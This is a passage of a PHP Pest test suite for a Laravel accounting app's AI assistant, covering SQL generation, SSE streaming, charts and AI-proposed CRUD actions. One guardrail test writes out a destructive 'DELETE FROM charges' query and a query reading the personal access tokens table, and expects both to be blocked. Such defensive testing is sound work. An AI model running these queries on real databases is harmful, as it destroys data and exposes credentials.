<?php

use App\Events\ModelChanged;
use App\Models\AuditLog;
use App\Models\Charge;
use App\Models\ChargeCategory;
use App\Models\ChatConversation;
use App\Models\ChatMessage;
use App\Models\CompanySetting;
use App\Models\Corporal;
use App\Models\DetailCharge;
use App\Models\DetailChargeCategory;
use App\Models\FortnightActivity;
use App\Models\OrderTransfer;
use App\Models\Role;
use App\Models\Section;
use App\Models\StaticCharge;
use App\Models\Supplier;
use App\Models\SupplierInvoice;
use App\Models\User;
use App\Models\Workforce;
use App\Services\AiDatabaseService;
use App\Services\AiFrontendUiSkillService;
use App\Services\DakhlaAccountingPromptService;
use App\Services\LMStudioService;
use App\Services\MoroccanTaxService;
use GuzzleHttp\Client;
use GuzzleHttp\Exception\ConnectException;
use GuzzleHttp\Handler\MockHandler;
use GuzzleHttp\HandlerStack;
use GuzzleHttp\Middleware;
use GuzzleHttp\Psr7\Request as PsrRequest;
use GuzzleHttp\Psr7\Response as PsrResponse;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Event;
use Laravel\Sanctum\Sanctum;

uses(RefreshDatabase::class);

/**
 * Helper to create a MockHandler-backed LMStudioService and bind it to the container.
 */
function bindMockedLmStudio(array $responses, array &$history = []): LMStudioService
{
    $mock = new MockHandler($responses);
    $stack = HandlerStack::create($mock);
    $stack->push(Middleware::history($history));
    $client = new Client(['handler' => $stack]);

    if (app()->bound(LMStudioService::class)) {
        $service = app(LMStudioService::class);
        $service->setClient($client);
        return $service;
    }

    $service = new LMStudioService($client, 'http://192.168.1.160:1234', 'qwen/qwen3.8-27b');
    app()->instance(LMStudioService::class, $service);

    return $service;
}

/**
 * Build an OpenAI-compatible SSE payload from structured chunks.
 */
function buildSseStreamBody(array $chunks): string
{
    $lines = [];
    foreach ($chunks as $chunk) {
        $lines[] = 'data: ' . json_encode($chunk, JSON_UNESCAPED_UNICODE) . "\n\n";
    }
    $lines[] = "data: [DONE]\n\n";

    return implode('', $lines);
}

/**
 * Parse custom SSE output emitted by /api/ai/chat/stream into ordered events.
 *
 * @return array<int, array{event: string, data: array<string, mixed>}>
 */
function parseSseOutput(string $raw): array
{
    $events = [];
    $blocks = preg_split("/\r?\n\r?\n/", trim($raw)) ?: [];
    foreach ($blocks as $block) {
        $eventName = 'message';
        $dataLines = [];
        foreach (preg_split("/\r?\n/", $block) ?: [] as $line) {
            if (str_starts_with($line, 'event:')) {
                $eventName = trim(substr($line, 6));
            } elseif (str_starts_with($line, 'data:')) {
                $dataLines[] = trim(substr($line, 5));
            }
        }
        if (!empty($dataLines)) {
            $json = implode("\n", $dataLines);
            $decoded = json_decode($json, true);
            $events[] = [
                'event' => $eventName,
                'data' => is_array($decoded) ? $decoded : ['raw' => $json],
            ];
        }
    }

    return $events;
}

function makeChatCompletionJson(string $content, string $reasoning = '', string $model = 'qwen/qwen3.8-27b'): PsrResponse
{
    return new PsrResponse(200, ['Content-Type' => 'application/json'], json_encode([
        'id' => 'chatcmpl-test',
        'object' => 'chat.completion',
        'model' => $model,
        'choices' => [
            [
                'index' => 0,
                'message' => [
                    'role' => 'assistant',
                    'content' => $content,
                    'reasoning_content' => $reasoning,
                ],
                'finish_reason' => 'stop',
            ],
        ],
    ]));
}

function makeModelsResponse(array $modelIds = ['qwen/qwen3.8-27b', 'text-embedding-nomic-embed-text-v1.5']): PsrResponse
{
    return new PsrResponse(200, ['Content-Type' => 'application/json'], json_encode([
        'object' => 'list',
        'data' => array_map(fn (string $id) => [
            'id' => $id,
            'object' => 'model',
            'owned_by' => 'organization_owner',
        ], $modelIds),
    ]));
}

test('requires sanctum authentication for AI assistant endpoints', function () {
    $this->getJson('/api/ai/models')->assertStatus(401);
    $this->postJson('/api/ai/chat/stream', ['message' => 'Hello'])->assertStatus(401);
    $this->postJson('/api/ai/actions/execute', ['action' => ['type' => 'insert', 'table' => 'static_charges']])->assertStatus(401);
});

test('discovers live LM Studio models, provides fallback when offline, and enforces User::isModelAllowed', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    // 1. Live models response
    bindMockedLmStudio([makeModelsResponse()]);
    $res = $this->getJson('/api/ai/models');
    $res->assertOk()
        ->assertJsonPath('lmstudio_online', true)
        ->assertJsonPath('source', 'live')
        ->assertJsonPath('default_model', 'qwen/qwen3.8-27b');

    $ids = array_column($res->json('models'), 'id');
    expect($ids)->toContain('qwen/qwen3.8-27b');
    expect($res->json('models.0.id'))->toBe('qwen/qwen3.8-27b');

    // 2. Offline fallback still preserves qwen/qwen3.8-27b
    bindMockedLmStudio([
        new ConnectException('Connection refused', new PsrRequest('GET', 'http://192.168.1.160:1234/v1/models')),
    ]);
    $fallback = $this->getJson('/api/ai/models');
    $fallback->assertOk()
        ->assertJsonPath('lmstudio_online', false)
        ->assertJsonPath('source', 'fallback')
        ->assertJsonPath('default_model', 'qwen/qwen3.8-27b');

    // 3. Restricted user with explicit allowed_ai_models cannot request unauthorized model
    $role = Role::create(['name' => 'Limited Operator', 'is_super_admin' => false, 'permissions' => ['charges.view', 'ai.select_model']]);
    $restricted = User::factory()->create([
        'role_id' => $role->id,
        'is_active' => true,
        'can_select_ai_model' => true,
        'allowed_ai_models' => ['gemini-4-carbon'],
        'default_ai_model' => 'gemini-4-carbon',
    ]);
    Sanctum::actingAs($restricted);
    bindMockedLmStudio([makeModelsResponse()]);

    $this->postJson('/api/ai/chat', [
        'message' => 'Hello',
        'model' => 'qwen/qwen3.8-27b',
    ])->assertStatus(403)
        ->assertJsonPath('code', 'model_not_allowed');
});

test('streams SSE events cleanly, separates reasoning_content and inline think tags, and falls back if reasoning_effort is unsupported', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    // Part A: SSE stream with delta.reasoning_content + delta.content + chart-spec
    $sseBody = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['role' => 'assistant', 'reasoning_content' => 'Analyzing Dakhla ']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['reasoning_content' => '0% TVA rule.']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'In Dakhla, TVA is **0%** (Exonéré).']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "\n```chart-spec\n{\"title\":\"Dakhla Tax\",\"type\":\"bar\",\"categories\":[\"HT\",\"TVA\"],\"series\":[{\"name\":\"DH\",\"data\":[10000,0]}]}\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    $history = [];
    bindMockedLmStudio([
        makeModelsResponse(),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseBody),
    ], $history);

    $response = $this->post('/api/ai/chat/stream', [
        'message' => 'Quel est le taux de TVA à Dakhla (avec graphique) ?',
        'thinking_level' => 'high',
        'locale' => 'fr',
    ]);

    $response->assertStatus(200);
    expect(strtolower((string) $response->headers->get('Content-Type')))->toContain('text/event-stream');
    expect($response->headers->get('X-Accel-Buffering'))->toBe('no');

    $events = parseSseOutput($response->streamedContent());
    $eventNames = array_column($events, 'event');

    expect($eventNames)->toContain('meta', 'stage', 'thinking', 'answer', 'chart', 'done');

    $thinkingText = implode('', array_map(fn ($e) => $e['data']['delta'] ?? '', array_values(array_filter($events, fn ($e) => $e['event'] === 'thinking'))));
    $answerText = implode('', array_map(fn ($e) => $e['data']['delta'] ?? '', array_values(array_filter($events, fn ($e) => $e['event'] === 'answer'))));

    expect($thinkingText)->toBe('Analyzing Dakhla 0% TVA rule.');
    expect($answerText)->toContain('0%');
    expect($answerText)->not->toContain('chart-spec');

    $chartEvent = collect($events)->firstWhere('event', 'chart');
    expect($chartEvent['data']['type'])->toBe('bar');
    expect($chartEvent['data']['dakhla_zero_tva'])->toBeTrue();

    $doneEvent = collect($events)->firstWhere('event', 'done');
    expect($doneEvent['data']['reasoning'])->toBe('Analyzing Dakhla 0% TVA rule.');
    expect($doneEvent['data']['message']['metadata']['dakhla_zero_tva'])->toBeTrue();

    // Verify request sent reasoning_effort = high
    $chatReqBody = json_decode((string) $history[1]['request']->getBody(), true);
    expect($chatReqBody['reasoning_effort'])->toBe('high');

    // Verify persisted conversation & messages
    expect(ChatConversation::forUser($admin->id)->count())->toBe(1);
    expect(ChatMessage::forUser($admin->id)->count())->toBe(2);

    // Part B: Defensive inline <think>...</think> split across chunks + reasoning_effort 400 fallback
    $inlineSse = buildSseStreamBody([
        ['model' => 'legacy-model', 'choices' => [['index' => 0, 'delta' => ['content' => '<thi']]]],
        ['model' => 'legacy-model', 'choices' => [['index' => 0, 'delta' => ['content' => 'nk>Step one ']]]],
        ['model' => 'legacy-model', 'choices' => [['index' => 0, 'delta' => ['content' => 'reasoning</thi']]]],
        ['model' => 'legacy-model', 'choices' => [['index' => 0, 'delta' => ['content' => 'nk>Clean answer']]]],
        ['model' => 'legacy-model', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    $fallbackHistory = [];
    $lm = bindMockedLmStudio([
        new PsrResponse(400, ['Content-Type' => 'application/json'], '{"error":"Unknown parameter: reasoning_effort"}'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $inlineSse),
    ], $fallbackHistory);

    $streamedThinking = '';
    $streamedAnswer = '';
    $res = $lm->streamChat(
        [['role' => 'user', 'content' => 'test']],
        ['reasoning_effort' => 'medium'],
        function (string $d) use (&$streamedThinking) {
            $streamedThinking .= $d;
        },
        function (string $d) use (&$streamedAnswer) {
            $streamedAnswer .= $d;
        }
    );

    expect($streamedThinking)->toBe('Step one reasoning');
    expect($streamedAnswer)->toBe('Clean answer');
    expect($res['reasoning'])->toBe('Step one reasoning');
    expect($res['content'])->toBe('Clean answer');
    expect($fallbackHistory)->toHaveCount(2);
    $retryPayload = json_decode((string) $fallbackHistory[1]['request']->getBody(), true);
    expect($retryPayload)->not->toHaveKey('reasoning_effort');
});

test('suppresses raw json and bare fenced chart-spec blocks during SSE streaming while preserving normal json blocks', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $jsonChartSse = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "Voici le résumé Dakhla.\n\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "json\n{\"title\":\"Dakhla Sales\",\"type\":\"bar\",\"categories\":[\"Jan\",\"Feb\"],\"series\":[{\"name\":\"DH\",\"data\":[1200,2400]}]}\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "\n\n```\n{\"title\":\"Ignored Bare Chart\",\"type\":\"donut\",\"categories\":[\"A\",\"B\"],\"series\":[10,20]}\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "\n\n```json\n{\"note\":\"example\"}\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $jsonChartSse),
    ]);

    $jsonChartRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Quel est le taux de TVA à Dakhla avec un graphique JSON ?',
        'locale' => 'fr',
    ]);
    $jsonChartRes->assertStatus(200);

    $rawStream = $jsonChartRes->streamedContent();
    $jsonChartEvents = parseSseOutput($rawStream);
    $streamedProse = implode('', array_map(
        fn ($e) => $e['data']['delta'] ?? '',
        array_values(array_filter($jsonChartEvents, fn ($e) => $e['event'] === 'answer'))
    ));

    expect($streamedProse)->toContain('Voici le résumé Dakhla.');
    expect($streamedProse)->toContain('"note":"example"');
    expect($streamedProse)->not->toContain('Dakhla Sales');
    expect($streamedProse)->not->toContain('Ignored Bare Chart');

    $jsonChartDone = collect($jsonChartEvents)->firstWhere('event', 'done');
    expect($jsonChartDone)->not->toBeNull();
    expect($jsonChartDone['data']['answer'])->not->toContain('Dakhla Sales');
    expect($jsonChartDone['data']['answer'])->not->toContain('Ignored Bare Chart');
    expect($jsonChartDone['data']['chart']['title'])->toBe('Dakhla Sales');
});

test('enforces Dakhla zero-TVA accounting rules and executes real DB SELECT query with self-correction retry', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $cat = ChargeCategory::create(['name' => 'Poisson Frais', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Dakhla Pêche SARL']);
    Charge::create([
        'date' => '2026-11-10',
        'charge_category_id' => $cat->id,
        'supplier_id' => $sup->id,
        'total_price' => 1500.00,
        'total_weight' => 150.00,
    ]);
    Charge::create([
        'date' => '2026-11-12',
        'charge_category_id' => $cat->id,
        'supplier_id' => $sup->id,
        'total_price' => 2500.00,
        'total_weight' => 250.00,
    ]);

    // Verify Dakhla zero-TVA helper & prompt contract
    $dakhlaPrompt = app(DakhlaAccountingPromptService::class);
    $summary = $dakhlaPrompt->calculateDakhlaInvoiceSummary(4000.00);
    expect($summary['tva_rate'])->toBe(0.0);
    expect($summary['tva_amount'])->toBe(0.0);
    expect($summary['net_a_payer'])->toBe(4000.0);
    expect($dakhlaPrompt->getDakhlaAccountingRulesPrompt())->toContain('DAKHLA DOES NOT APPLY TVA');

    // SQL pass 1 fails on bad column -> triggers self-correction -> SQL pass 2 succeeds -> Answer stream returns grounded totals
    $history = [];
    $sseAnswer = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['reasoning_content' => 'Checking charges totals in Dakhla (0% TVA).']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Total des charges pour Dakhla Pêche SARL : **4 000.00 DH** HT (Net, 0% TVA).']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        // Faulty SQL (non-existent column total_montant)
        makeChatCompletionJson('SELECT supplier_id, SUM(total_montant) AS total_dh FROM charges WHERE deleted_at IS NULL GROUP BY supplier_id'),
        // Self-corrected SQL
        makeChatCompletionJson('SELECT s.name AS supplier_name, COALESCE(SUM(c.total_price), 0) AS total_price_dh, COALESCE(SUM(c.total_weight), 0) AS total_weight_kg FROM charges c INNER JOIN suppliers s ON s.id = c.supplier_id WHERE c.deleted_at IS NULL GROUP BY s.id, s.name'),
        // Streamed answer
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseAnswer),
    ], $history);

    $res = $this->post('/api/ai/chat/stream', [
        'message' => 'Donne-moi le total des charges par fournisseur avec TVA Dakhla',
        'locale' => 'fr',
    ]);
    $res->assertStatus(200);

    $events = parseSseOutput($res->streamedContent());
    $sqlEvent = collect($events)->firstWhere('event', 'sql');
    expect($sqlEvent)->not->toBeNull();
    expect($sqlEvent['data']['dataFound'])->toBeTrue();
    expect($sqlEvent['data']['rowCount'])->toBe(1);
    expect((float) $sqlEvent['data']['previewRows'][0]['total_price_dh'])->toBe(4000.0);

    // Ensure synthesis prompt sent to LM Studio contained real DB total (4000) and Dakhla 0% TVA rules
    $synthesisReq = json_decode((string) $history[3]['request']->getBody(), true);
    expect($synthesisReq['messages'][0]['content'])->toContain('DAKHLA DOES NOT APPLY TVA');
    $lastUserMsg = end($synthesisReq['messages'])['content'];
    expect($lastUserMsg)->toContain('4000');

    // Read-only guardrail test: destructive queries blocked
    $aiDb = app(AiDatabaseService::class);
    $blocked = $aiDb->executeSelectQuery('DELETE FROM charges');
    expect($blocked['success'])->toBeFalse();
    $blockedToken = $aiDb->executeSelectQuery('SELECT * FROM personal_access_tokens');
    expect($blockedToken['success'])->toBeFalse();
});

test('executes real DB INSERT, UPDATE, and DELETE CRUD inside transaction, broadcasts ModelChanged, enforces RBAC, and returns Rule 5 snackbar', function () {
    Event::fake([ModelChanged::class]);

    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    // 1. INSERT via POST /api/ai/actions/execute
    $insertRes = $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'insert',
            'table' => 'static_charges',
            'summary' => 'Add electricity charge',
            'records' => [
                [
                    'name_fr' => 'Électricité Chambre Froide Test',
                    'name_en' => 'Cold Storage Electricity Test',
                    'amount' => 12500.00,
                    'date_range_type' => 'ongoing',
                    'is_active' => true,
                ],
            ],
        ],
    ]);

    $insertRes->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('action', 'insert')
        ->assertJsonPath('table', 'static_charges')
        ->assertJsonPath('model', 'StaticCharge')
        ->assertJsonPath('affected_count', 1)
        ->assertJsonPath('snackbar.show', true)
        ->assertJsonPath('snackbar.summary_fields.total_amount_dh', 12500);

    $recordId = (int) $insertRes->json('record_id');
    expect($recordId)->toBeGreaterThan(0);
    expect(StaticCharge::find($recordId))->not->toBeNull();
    expect(AuditLog::where('auditable_type', 'StaticCharge')->where('auditable_id', $recordId)->where('action', 'created')->exists())->toBeTrue();

    Event::assertDispatched(ModelChanged::class, function (ModelChanged $e) use ($recordId) {
        return $e->model === 'StaticCharge' && $e->action === 'created' && $e->recordId === $recordId;
    });

    // 2. UPDATE via POST /api/ai/actions/execute
    $updateRes = $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'update',
            'table' => 'static_charges',
            'where' => ['id' => $recordId],
            'data' => ['amount' => 15000.00],
        ],
    ]);

    $updateRes->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('action', 'update')
        ->assertJsonPath('affected_count', 1)
        ->assertJsonPath('snackbar.summary_fields.total_amount_dh', 15000);

    expect((float) StaticCharge::find($recordId)->amount)->toBe(15000.00);
    Event::assertDispatched(ModelChanged::class, function (ModelChanged $e) use ($recordId) {
        return $e->model === 'StaticCharge' && $e->action === 'updated' && $e->recordId === $recordId;
    });

    // 3. DELETE (soft delete) via POST /api/ai/actions/execute
    $deleteRes = $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'delete',
            'table' => 'static_charges',
            'where' => ['id' => $recordId],
        ],
    ]);

    $deleteRes->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('action', 'delete')
        ->assertJsonPath('affected_count', 1);

    expect(StaticCharge::find($recordId))->toBeNull();
    expect(StaticCharge::withTrashed()->find($recordId))->not->toBeNull();
    Event::assertDispatched(ModelChanged::class, function (ModelChanged $e) use ($recordId) {
        return $e->model === 'StaticCharge' && $e->action === 'deleted' && $e->recordId === $recordId;
    });

    // 4. Protected tables are forbidden even for Super Admin
    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'migrations', 'where' => ['id' => 1]],
    ])->assertStatus(403)
        ->assertJsonPath('success', false);

    // 5. Unauthorized non-admin user cannot execute CRUD
    $viewerRole = Role::create(['name' => 'Viewer', 'is_super_admin' => false, 'permissions' => ['charges.view']]);
    $viewer = User::factory()->create(['role_id' => $viewerRole->id, 'is_active' => true, 'allowed_ai_crud' => []]);
    Sanctum::actingAs($viewer);

    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'insert',
            'table' => 'static_charges',
            'records' => [['name_fr' => 'Unauthorized', 'amount' => 100]],
        ],
    ])->assertStatus(403)
        ->assertJsonPath('success', false);
});

test('accepts CRUD intent field in validateCrudProposal and live chat stream proposal without false positive', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    // 1. Direct AiDatabaseService::validateCrudProposal with 'intent' => 'insert'
    $aiDb = app(AiDatabaseService::class);
    $validation = $aiDb->validateCrudProposal($admin, [
        'intent' => 'insert',
        'table' => 'static_charges',
        'summary' => 'Create QA static charge',
        'records' => [
            [
                'name_fr' => 'QA_INTENT_TEST',
                'name_en' => 'QA_INTENT_TEST',
                'amount' => 123.45,
                'date_range_type' => 'ongoing',
                'is_active' => true,
            ],
        ],
    ]);
    expect($validation['valid'])->toBeTrue();
    expect($validation['error'])->toBeNull();
    expect($validation['normalized']['action'])->toBe('insert');

    // 2. End-to-end /api/ai/chat/stream when CRUD intent classifier returns "intent": "insert"
    $sseCrud = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Ready to insert `QA_INTENT_TEST` into `static_charges`.']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson(json_encode([
            'intent' => 'insert',
            'confidence' => 0.98,
            'table' => 'static_charges',
            'summary' => 'Insert QA_INTENT_TEST static charge (123.45 DH)',
            'records' => [
                [
                    'name_fr' => 'QA_INTENT_TEST',
                    'name_en' => 'QA_INTENT_TEST',
                    'amount' => 123.45,
                    'date_range_type' => 'ongoing',
                    'is_active' => true,
                ],
            ],
        ])),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseCrud),
    ]);

    $res = $this->post('/api/ai/chat/stream', [
        'message' => 'Create a static charge record in table static_charges with name_fr="QA_INTENT_TEST", amount=123.45',
        'locale' => 'en',
    ]);
    $res->assertStatus(200);

    $events = parseSseOutput($res->streamedContent());
    $actionEvent = collect($events)->firstWhere('event', 'action');
    expect($actionEvent)->not->toBeNull();
    expect($actionEvent['data']['valid'])->toBeTrue();
    expect($actionEvent['data']['status'])->toBe('pending');
    expect($actionEvent['data']['validation_error'])->toBeNull();
    expect($actionEvent['data']['type'])->toBe('insert');

    // 3. If initial CRUD classification is invalid, valid ```action-proposal from synthesis replaces it cleanly
    $sseFallbackAction = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "Prepared valid record.\n\n```action-proposal\n{\"type\":\"insert\",\"table\":\"static_charges\",\"summary\":\"Recovered valid insert\",\"records\":[{\"name_fr\":\"QA_RECOVERED\",\"amount\":250,\"date_range_type\":\"ongoing\",\"is_active\":true}]}\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson(json_encode([
            'intent' => 'insert',
            'table' => 'static_charges',
            'records' => [], // missing records -> invalid initial proposal
        ])),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseFallbackAction),
    ]);

    $recoveredRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Add a static charge QA_RECOVERED of 250 DH',
        'locale' => 'en',
    ]);
    $recoveredRes->assertStatus(200);

    $recoveredEvents = parseSseOutput($recoveredRes->streamedContent());
    $actionEvents = array_values(array_filter($recoveredEvents, fn ($e) => $e['event'] === 'action'));
    $lastAction = end($actionEvents);
    expect($lastAction['data']['valid'])->toBeTrue();
    expect($lastAction['data']['status'])->toBe('pending');
    expect($lastAction['data']['validation_error'])->toBeNull();
    expect($lastAction['data']['records'][0]['name_fr'])->toBe('QA_RECOVERED');
});

test('suppresses charts and expect_chart flag on text-only, entity lookup, and CRUD prompts while emitting charts on statistical requests', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $cat1 = ChargeCategory::create(['name' => 'Congelé', 'is_allow_negative' => false]);
    $cat2 = ChargeCategory::create(['name' => 'Frais', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Dakhla Pêche']);
    Charge::create(['date' => '2026-11-10', 'charge_category_id' => $cat1->id, 'supplier_id' => $sup->id, 'total_price' => 5000, 'total_weight' => 500]);
    Charge::create(['date' => '2026-11-12', 'charge_category_id' => $cat2->id, 'supplier_id' => $sup->id, 'total_price' => 3000, 'total_weight' => 300]);

    // 1. Explicit "sans graphique" / "no chart" suppresses chart even with >= 2 SQL rows AND LLM-emitted chart-spec
    $sseWithUnwantedChart = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "Voici le détail en texte.\n\n```chart-spec\n{\"title\":\"Unwanted\",\"type\":\"bar\",\"categories\":[\"Congelé\",\"Frais\"],\"series\":[{\"name\":\"DH\",\"data\":[5000,3000]}]}\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT cc.name AS category, SUM(c.total_price) AS total_dh FROM charges c INNER JOIN charge_categories cc ON cc.id = c.charge_category_id WHERE c.deleted_at IS NULL GROUP BY cc.id, cc.name'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseWithUnwantedChart),
    ]);

    $noChartRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Donne les charges par catégorie sans graphique',
        'locale' => 'fr',
    ]);
    $noChartRes->assertStatus(200);
    $noChartEvents = parseSseOutput($noChartRes->streamedContent());
    $synthStage1 = collect($noChartEvents)->first(fn ($e) => $e['event'] === 'stage' && ($e['data']['stage'] ?? '') === 'synthesizing');
    $done1 = collect($noChartEvents)->firstWhere('event', 'done');

    expect($synthStage1['data']['expect_chart'])->toBeFalse();
    expect($synthStage1['data']['visual_intent'])->toBe('none');
    expect(collect($noChartEvents)->firstWhere('event', 'chart'))->toBeNull();
    expect($done1['data']['chart'])->toBeNull();
    expect($done1['data']['metadata']['chart'])->toBeNull();
    expect($done1['data']['metadata']['visual_intent'])->toBe('none');
    expect($done1['data']['answer'])->toContain('Voici le détail en texte.');

    // 2. Plain entity directory lookup (without "no chart") returns expect_chart: false and chart: null even with >= 2 rows
    \App\Models\Warehouse::create(['name' => 'Chambre Froide A', 'total_weight' => 1200]);
    \App\Models\Warehouse::create(['name' => 'Chambre Froide B', 'total_weight' => 800]);

    $sseWarehouses = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Active warehouses: Chambre Froide A, Chambre Froide B. Dakhla applies 0% TVA.']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT id, name, total_weight FROM warehouses WHERE deleted_at IS NULL'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseWarehouses),
    ]);

    $lookupRes = $this->post('/api/ai/chat/stream', [
        'message' => 'List our active warehouses',
        'locale' => 'en',
    ]);
    $lookupRes->assertStatus(200);
    $lookupEvents = parseSseOutput($lookupRes->streamedContent());
    $synthStage2 = collect($lookupEvents)->first(fn ($e) => $e['event'] === 'stage' && ($e['data']['stage'] ?? '') === 'synthesizing');
    $done2 = collect($lookupEvents)->firstWhere('event', 'done');

    expect($synthStage2['data']['expect_chart'])->toBeFalse();
    expect($synthStage2['data']['visual_intent'])->toBe('none');
    expect(collect($lookupEvents)->firstWhere('event', 'chart'))->toBeNull();
    expect($done2['data']['chart'])->toBeNull();

    // 3. Statistical / chart prompt returns expect_chart: true and chart !== null
    $sseChart = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "Voici les statistiques des charges à Dakhla (0% TVA).\n\n```chart-spec\n{\"title\":\"Charges par Catégorie\",\"type\":\"bar\",\"categories\":[\"Congelé\",\"Frais\"],\"series\":[{\"name\":\"Total DH\",\"data\":[5000,3000]}]}\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT cc.name AS category, SUM(c.total_price) AS total_dh FROM charges c INNER JOIN charge_categories cc ON cc.id = c.charge_category_id WHERE c.deleted_at IS NULL GROUP BY cc.id, cc.name'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseChart),
    ]);

    $chartRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Show me statistics and a bar chart of charges by category in Dakhla',
        'locale' => 'en',
    ]);
    $chartRes->assertStatus(200);
    $chartEvents = parseSseOutput($chartRes->streamedContent());
    $synthStage3 = collect($chartEvents)->first(fn ($e) => $e['event'] === 'stage' && ($e['data']['stage'] ?? '') === 'synthesizing');
    $done3 = collect($chartEvents)->firstWhere('event', 'done');

    expect($synthStage3['data']['expect_chart'])->toBeTrue();
    expect($synthStage3['data']['visual_intent'])->toBe('prefer_chart');
    expect($done3['data']['chart'])->not->toBeNull();
    expect($done3['data']['chart']['type'])->toBe('bar');

    // 4. CRUD action returns expect_chart: false and chart === null
    $sseCrud = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Ready to insert static charge.']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson(json_encode([
            'intent' => 'insert',
            'table' => 'static_charges',
            'records' => [['name_fr' => 'QA_TEXT_ONLY', 'amount' => 100, 'date_range_type' => 'ongoing', 'is_active' => true]],
        ])),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseCrud),
    ]);

    $crudRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Create static charge QA_TEXT_ONLY of 100 DH',
        'locale' => 'en',
    ]);
    $crudRes->assertStatus(200);
